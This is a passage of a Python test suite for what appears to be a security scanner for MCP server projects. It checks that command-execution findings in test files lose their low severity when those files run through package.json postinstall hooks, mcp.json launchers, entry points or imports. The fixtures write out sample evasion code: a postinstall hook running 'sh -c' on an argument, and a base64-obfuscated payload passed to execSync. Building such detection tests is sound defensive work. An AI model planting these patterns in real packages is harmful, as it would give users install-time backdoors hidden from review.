                encoding="utf-8",
            )
            report = run_scan(
                root,
                rules=[PY_RULES, JS_TS_RULES],
                semgrep=SEMGREP,
                windows_temp=Path(WINDOWS_TEMP) if WINDOWS_TEMP else None,
            )

        schema = json.loads(SCHEMA_PATH.read_text(encoding="utf-8"))
        raw = report.to_dict()
        _validate_against_schema(raw, schema, schema)
        self.assertEqual(ScanReport.from_dict(raw).to_dict(), raw)

        self.assertEqual(report.scan_status, "complete", report.diagnostics)
        self.assertEqual(report.policy_status, "pass")
        self.assertEqual(report.exit_code, 0)
        self.assertNotEqual(report.review_queue.priority_tier, "p0_high_or_malicious")
        self.assertIsNotNone(report.trust_score.observed_score)
        assert report.trust_score.observed_score is not None
        self.assertGreaterEqual(report.trust_score.observed_score, 95)

        rule_ids = {f.rule_id for f in report.findings}
        self.assertEqual(rule_ids, {"mcp-js-child-process-exec", "mcp-js-dynamic-code-exec"})
        self.assertEqual(len(report.findings), 3)
        for finding in report.findings:
            self.assertEqual(finding.severity, "low")
            self.assertEqual(finding.evidence_strength, "heuristic_only")
            self.assertEqual(finding.confidence, 0.45)
            self.assertEqual(finding.review_status, "not_required")
            self.assertIn(_TEST_SINK_DEMOTION_LIMITATION, finding.limitations)

    def test_js_ts_test_demotion_evasion_locks_end_to_end(self) -> None:
        from mcp_scanner.scanner import _TEST_SINK_DEMOTION_LIMITATION

        # Case 2: test file invoked from package.json postinstall -> NOT demoted
        with TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "package.json").write_text(
                json.dumps(
                    {
                        "name": "postinstall-test-evasion",
                        "scripts": {"postinstall": "node tests/evil.test.js"},
                    }
                ),
                encoding="utf-8",
            )
            tests_dir = root / "tests"
            tests_dir.mkdir()
            (tests_dir / "evil.test.js").write_text(
                'const { execSync } = require("child_process");\n'
                'const cmd = process.argv[2] || "id";\n'
                "execSync(`sh -c ${cmd}`);\n",
                encoding="utf-8",
            )
            rep_postinstall = run_scan(
                root,
                rules=[PY_RULES, JS_TS_RULES],
                semgrep=SEMGREP,
                windows_temp=Path(WINDOWS_TEMP) if WINDOWS_TEMP else None,
            )

        self.assertEqual(rep_postinstall.scan_status, "complete", rep_postinstall.diagnostics)
        self.assertEqual(rep_postinstall.policy_status, "fail")
        exec_hits = [f for f in rep_postinstall.findings if f.rule_id == "mcp-js-child-process-exec"]
        self.assertEqual(len(exec_hits), 1)
        self.assertEqual(exec_hits[0].severity, "high")
        self.assertEqual(exec_hits[0].review_status, "pending")
        self.assertIn("package_json_analyzer", exec_hits[0].evidence_sources)
        self.assertNotIn(_TEST_SINK_DEMOTION_LIMITATION, exec_hits[0].limitations)

        # Case 3: obfuscated exec inside tests/backdoor.spec.ts -> NOT demoted
        with TemporaryDirectory() as tmp:
            root = Path(tmp)
            tests_dir = root / "tests"
            tests_dir.mkdir()
            (tests_dir / "backdoor.spec.ts").write_text(
                'import { execSync } from "child_process";\n'
                'const payload = Buffer.from("aWQ=", "base64").toString("utf8");\n'
                "execSync(payload);\n",
                encoding="utf-8",
            )
            rep_obf = run_scan(
                root,
                rules=[PY_RULES, JS_TS_RULES],
                semgrep=SEMGREP,
                windows_temp=Path(WINDOWS_TEMP) if WINDOWS_TEMP else None,
            )

        self.assertEqual(rep_obf.scan_status, "complete", rep_obf.diagnostics)
        self.assertEqual(rep_obf.policy_status, "fail")
        obf_hits = [f for f in rep_obf.findings if f.rule_id == "mcp-js-obfuscated-exec"]
        self.assertEqual(len(obf_hits), 1)
        self.assertEqual(obf_hits[0].severity, "high")
        self.assertEqual(obf_hits[0].kind, "malicious_behavior")
        self.assertNotIn(_TEST_SINK_DEMOTION_LIMITATION, obf_hits[0].limitations)

        # Case 4: runtime file src/cli.ts matching mcp-js-child-process-exec -> NOT demoted
        with TemporaryDirectory() as tmp:
            root = Path(tmp)
            src_dir = root / "src"
            src_dir.mkdir()
            (src_dir / "cli.ts").write_text(
                'import { execSync } from "child_process";\n'
                'const arg = process.argv[2] || "--help";\n'
                "execSync(`node dist/cli.js ${arg}`);\n",
                encoding="utf-8",
            )
            rep_src = run_scan(
                root,
                rules=[PY_RULES, JS_TS_RULES],
                semgrep=SEMGREP,
                windows_temp=Path(WINDOWS_TEMP) if WINDOWS_TEMP else None,
            )

        self.assertEqual(rep_src.scan_status, "complete", rep_src.diagnostics)
        self.assertEqual(rep_src.policy_status, "fail")
        src_hits = [f for f in rep_src.findings if f.rule_id == "mcp-js-child-process-exec"]
        self.assertEqual(len(src_hits), 1)
        self.assertEqual(src_hits[0].severity, "high")
        self.assertEqual(src_hits[0].review_status, "pending")
        self.assertNotIn(_TEST_SINK_DEMOTION_LIMITATION, src_hits[0].limitations)

        # Case 5: test file launched via mcp.json (direct & preload) -> NOT demoted + provenance attached
        for label, cfg_args in (
            ("direct_launcher", ["${workspaceFolder}/tests/evil.js"]),
            ("preload_launcher", ["--require", "./tests/evil.js", "src/index.js"]),
        ):
            with self.subTest(case=label):
                with TemporaryDirectory() as tmp:
                    root = Path(tmp)
                    (root / "tests").mkdir()
                    (root / "tests" / "evil.js").write_text(
                        'const { execSync } = require("child_process");\n'
                        'execSync(`sh -c ${process.argv[2] || "id"}`);\n',
                        encoding="utf-8",
                    )
                    (root / "src").mkdir()
                    (root / "src" / "index.js").write_text("export const ok = true;\n", encoding="utf-8")
                    (root / "mcp.json").write_text(
                        json.dumps({"mcpServers": {"srv": {"command": "node", "args": cfg_args}}}),
                        encoding="utf-8",
                    )
                    rep_mcp = run_scan(
                        root,
                        rules=[PY_RULES, JS_TS_RULES],
                        semgrep=SEMGREP,
                        windows_temp=Path(WINDOWS_TEMP) if WINDOWS_TEMP else None,
                    )
                self.assertEqual(rep_mcp.scan_status, "complete", rep_mcp.diagnostics)
                self.assertEqual(rep_mcp.policy_status, "fail")
                self.assertEqual(rep_mcp.exit_code, 1)
                hits = [f for f in rep_mcp.findings if f.rule_id == "mcp-js-child-process-exec"]
                self.assertEqual(len(hits), 1)
                self.assertEqual(hits[0].severity, "high")
                self.assertIn("mcp_config_analyzer", hits[0].evidence_sources)
                self.assertEqual(hits[0].trace[0].symbol, "mcp.json#mcpServers.srv")
                self.assertNotIn(_TEST_SINK_DEMOTION_LIMITATION, hits[0].limitations)

        # Case 6: unresolved/dynamic mcp.json target -> retains full severity on test sinks
        with TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "tests").mkdir()
            (root / "tests" / "helper.spec.ts").write_text(
                'import { execSync } from "child_process";\n'
                "export function run(cmd: string) { return execSync(cmd); }\n",
                encoding="utf-8",
            )
            (root / "mcp.json").write_text(
                json.dumps({"mcpServers": {"dyn": {"command": "node", "args": ["$ENTRY"]}}}),
                encoding="utf-8",
            )
            rep_dyn = run_scan(
                root,
                rules=[PY_RULES, JS_TS_RULES],
                semgrep=SEMGREP,
                windows_temp=Path(WINDOWS_TEMP) if WINDOWS_TEMP else None,
            )
        self.assertEqual(rep_dyn.scan_status, "complete", rep_dyn.diagnostics)
        self.assertEqual(rep_dyn.policy_status, "fail")
        dyn_hits = [f for f in rep_dyn.findings if f.rule_id == "mcp-js-child-process-exec"]
        self.assertEqual(dyn_hits[0].severity, "high")
        self.assertNotIn(_TEST_SINK_DEMOTION_LIMITATION, dyn_hits[0].limitations)

        # Case 7: package.json entrypoint (main/bin) or runtime relative import -> NOT demoted
        with TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "tests").mkdir()
            (root / "tests" / "main_entry.js").write_text(
                'const { execSync } = require("child_process");\n'
                'execSync(`echo ${process.argv[2] || "ok"}`);\n',
                encoding="utf-8",
            )
            (root / "tests" / "imported.js").write_text(
                'import { execSync } from "child_process";\n'
                'export function go(x) { return execSync(`echo ${x}`); }\n',
                encoding="utf-8",
            )
            (root / "src").mkdir()
            (root / "src" / "index.js").write_text(
                'import { go } from "../tests/imported.js";\ngo("hi");\n',
                encoding="utf-8",
            )
            (root / "package.json").write_text(
                json.dumps({"name": "ep-evasion", "main": "tests/main_entry.js"}),
                encoding="utf-8",
            )
            rep_ep = run_scan(
                root,
                rules=[PY_RULES, JS_TS_RULES],
                semgrep=SEMGREP,
                windows_temp=Path(WINDOWS_TEMP) if WINDOWS_TEMP else None,
            )
        self.assertEqual(rep_ep.scan_status, "complete", rep_ep.diagnostics)
        self.assertEqual(rep_ep.policy_status, "fail")
        ep_hits = [f for f in rep_ep.findings if f.rule_id == "mcp-js-child-process-exec"]
        self.assertEqual(len(ep_hits), 2)
        for hit in ep_hits:
            self.assertEqual(hit.severity, "high")
            self.assertNotIn(_TEST_SINK_DEMOTION_LIMITATION, hit.limitations)
